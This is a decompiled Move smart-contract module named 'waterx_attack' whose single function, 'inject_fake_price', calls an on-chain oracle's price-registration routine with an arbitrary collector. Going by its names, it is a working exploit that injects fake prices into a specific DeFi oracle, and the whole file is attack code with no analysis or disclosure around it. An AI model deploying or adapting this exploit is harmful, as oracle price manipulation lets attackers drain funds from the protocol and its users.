module 0x35fda8e56268f56e14dea47bc0e5df56a5f863d40f38491387bfcb4bd502d513::waterx_attack {
    public entry fun inject_fake_price(arg0: &mut 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::Oracle, arg1: 0x1::string::String) {
        0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::register_price_at_timestamp(arg0, 0xd6fd5fa8be2f2cb3042fbb11f31f26c27280676f6a08681b16cbb5e4cb64f24e::oracle::new_collector(arg1));
    }

    // decompiled from Move bytecode v7
}

